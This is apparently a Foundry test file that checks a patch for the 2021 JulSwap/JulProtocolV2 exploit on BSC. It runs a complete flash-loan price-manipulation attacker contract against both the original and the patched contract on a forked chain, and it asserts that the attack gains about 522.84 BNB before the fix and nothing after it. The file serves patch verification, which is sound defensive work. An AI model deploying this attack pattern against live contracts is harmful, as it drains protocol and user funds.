// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the JulSwap / JulProtocolV2 exploit (BSC, May 2021).
//
// The fix (patch/fix.diff): addBNB() reads the JULb/WBNB pair's blockTimestampLast and
// reverts if the pool's reserves were updated in the current block, so the protocol never
// pairs its own JULb at a spot price set earlier in the same transaction. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/JulProtocolV2.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2021-05-JulSwap_exp --match-path test/JulSwap_patch.sol -vv

interface IERC20Lite {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLite {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function balanceOf(address) external view returns (uint256);
}

interface IBNBRouterLite {
    function swapExactTokensForBNB(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
    function swapExactBNBForTokens(uint256 amountOutMin, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
    function swapBNBForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amounts);
}

interface IJulProtocolV2Lite {
    function addBNB() external payable returns (uint256 amountToken, uint256 amountBNB, uint256 liquidity);
    function protocolusers(address)
        external
        view
        returns (uint256 amountBNB, uint256 lastDepositedDate, uint256 pendingBNB);
}

address constant FLASH_PAIR = 0x0242c5C11E3eaeb53298b45C7395DbaDc8a120E7; // JULb flash-loan source
address constant JULB = 0x32dFFc3fE8E3EF3571bF8a72c0d0015C5373f41D;
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant ROUTER = 0xbd67d157502A23309Db761c41965600c2Ec788b2;
address constant JUL_PROTOCOL = 0x41a2F9AB325577f92e8653853c12823b35fb35c4;
address constant POOL = 0xCcFE1A5b6e4aD16A4e41A9142673dEc829f39402; // JULb/WBNB pair (token0 = JULb)

/// The DeFiHackLabs attack from test/JulSwap_exp.sol (same calls, same constants), moved into
/// its own contract so it can run against both versions.
contract JulSwapAttacker {
    function run() external {
        IPairLite(FLASH_PAIR).swap(70_000 ether, 0, address(this), "1");
    }

    function BSCswapCall(address, uint256 amount0, uint256, bytes memory) external {
        IERC20Lite(JULB).approve(ROUTER, type(uint256).max);

        address[] memory path0 = new address[](2);
        path0[0] = JULB;
        path0[1] = WBNB;
        IBNBRouterLite(ROUTER).swapExactTokensForBNB(amount0, 1, path0, address(this), 1_622_156_211);

        IJulProtocolV2Lite(JUL_PROTOCOL).addBNB{value: 515 ether}();

        address[] memory path1 = new address[](2);
        path1[0] = WBNB;
        path1[1] = JULB;
        IBNBRouterLite(ROUTER).swapBNBForExactTokens{value: 885.146882180525770269 ether}(
            70_310_631_895_687_061_183_551, path1, address(this), 1_622_156_211
        );
        IERC20Lite(JULB).transfer(FLASH_PAIR, 70_210_631_895_687_061_183_551);
    }

    receive() external payable {}
}

contract JulSwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x41a2f9ab325577f92e8653853c12823b35fb35c4.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 7_785_586);
        vm.label(JUL_PROTOCOL, "JulProtocolV2");
        vm.label(POOL, "JULb/WBNB pair");
        vm.label(FLASH_PAIR, "JULb flash pair");
    }

    function _applyPatch() internal {
        vm.etch(JUL_PROTOCOL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _protocolJul() internal view returns (uint256) {
        return IERC20Lite(JULB).balanceOf(JUL_PROTOCOL);
    }

    /// Control: on the original code the attack nets ~522.84 BNB, paid for with the protocol's JULb.
    function test_vulnerable_exploitDrainsBNB() public {
        uint256 julBefore = _protocolJul();
        JulSwapAttacker attacker = new JulSwapAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker BNB profit", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: protocol JULb before", julBefore, 18);
        emit log_named_decimal_uint("vulnerable: protocol JULb after", _protocolJul(), 18);
        assertEq(address(attacker).balance, 522_838_342_910_629_238_613, "attack nets 522.84 BNB");
        assertGt(julBefore - _protocolJul(), 144_000 ether, "protocol paired >144k JULb at the crashed price");
    }

    /// The same attack against the patched contract reverts; nothing changes hands.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 julBefore = _protocolJul();
        (uint112 r0Before, uint112 r1Before,) = IPairLite(POOL).getReserves();
        uint256 lpBefore = IPairLite(POOL).balanceOf(JUL_PROTOCOL);

        JulSwapAttacker attacker = new JulSwapAttacker();
        vm.expectRevert(bytes("Pool reserves changed in this block"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPairLite(POOL).getReserves();
        emit log_named_decimal_uint("patched: attacker BNB", address(attacker).balance, 18);
        emit log_named_decimal_uint("patched: protocol JULb", _protocolJul(), 18);
        emit log_named_decimal_uint("patched: pool WBNB reserve", r1After, 18);
        assertEq(address(attacker).balance, 0, "attacker gains nothing");
        assertEq(_protocolJul(), julBefore, "protocol keeps all its JULb");
        assertEq(IPairLite(POOL).balanceOf(JUL_PROTOCOL), lpBefore, "no liquidity added");
        assertEq(r0After, r0Before, "pool JULb reserve unchanged");
        assertEq(r1After, r1Before, "pool WBNB reserve unchanged");
    }

    /// An honest deposit in a later block, at the untouched price, still works and pairs the
    /// protocol's JULb at the honest spot ratio.
    function test_patched_honestDepositStillWorks() public {
        _applyPatch();
        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);

        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);
        (uint112 rJul, uint112 rWbnb,) = IPairLite(POOL).getReserves();
        uint256 julBefore = _protocolJul();
        uint256 lpBefore = IPairLite(POOL).balanceOf(JUL_PROTOCOL);

        vm.prank(alice);
        (uint256 amountToken, uint256 amountBNB, uint256 liquidity) =
            IJulProtocolV2Lite(JUL_PROTOCOL).addBNB{value: 10 ether}();

        emit log_named_decimal_uint("honest: JULb paired for 10 BNB", amountToken, 18);
        // The router re-derives the BNB side from the token amount, rounding down by 1 wei
        // (unchanged behaviour of the original contract; the wei is refunded to the protocol).
        assertApproxEqAbs(amountBNB, 10 ether, 1, "10 BNB added");
        assertEq(amountToken, (10 ether * uint256(rJul)) / uint256(rWbnb), "JULb sized at the honest price");
        assertEq(julBefore - _protocolJul(), amountToken, "protocol paid exactly that JULb");
        assertEq(IPairLite(POOL).balanceOf(JUL_PROTOCOL), lpBefore + liquidity, "LP minted to the protocol");
        (uint256 deposited, uint256 lastDate,) = IJulProtocolV2Lite(JUL_PROTOCOL).protocolusers(alice);
        assertEq(deposited, 10 ether, "deposit recorded");
        assertEq(lastDate, block.timestamp, "deposit date recorded");
    }

    /// The guard is what bites: an honest deposit right after any swap in the same block is
    /// refused, and the same deposit one block later goes through.
    function test_patched_sameBlockSwapThenDepositRejected() public {
        _applyPatch();
        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);

        address trader = makeAddr("trader");
        vm.deal(trader, 1 ether);
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = JULB;
        vm.prank(trader);
        IBNBRouterLite(ROUTER).swapExactBNBForTokens{value: 1 ether}(1, path, trader, block.timestamp);

        address alice = makeAddr("alice");
        vm.deal(alice, 10 ether);
        vm.prank(alice);
        vm.expectRevert(bytes("Pool reserves changed in this block"));
        IJulProtocolV2Lite(JUL_PROTOCOL).addBNB{value: 10 ether}();

        vm.warp(block.timestamp + 3);
        vm.roll(block.number + 1);
        vm.prank(alice);
        IJulProtocolV2Lite(JUL_PROTOCOL).addBNB{value: 10 ether}();
        (uint256 deposited,,) = IJulProtocolV2Lite(JUL_PROTOCOL).protocolusers(alice);
        assertEq(deposited, 10 ether, "deposit goes through in the next block");
    }
}
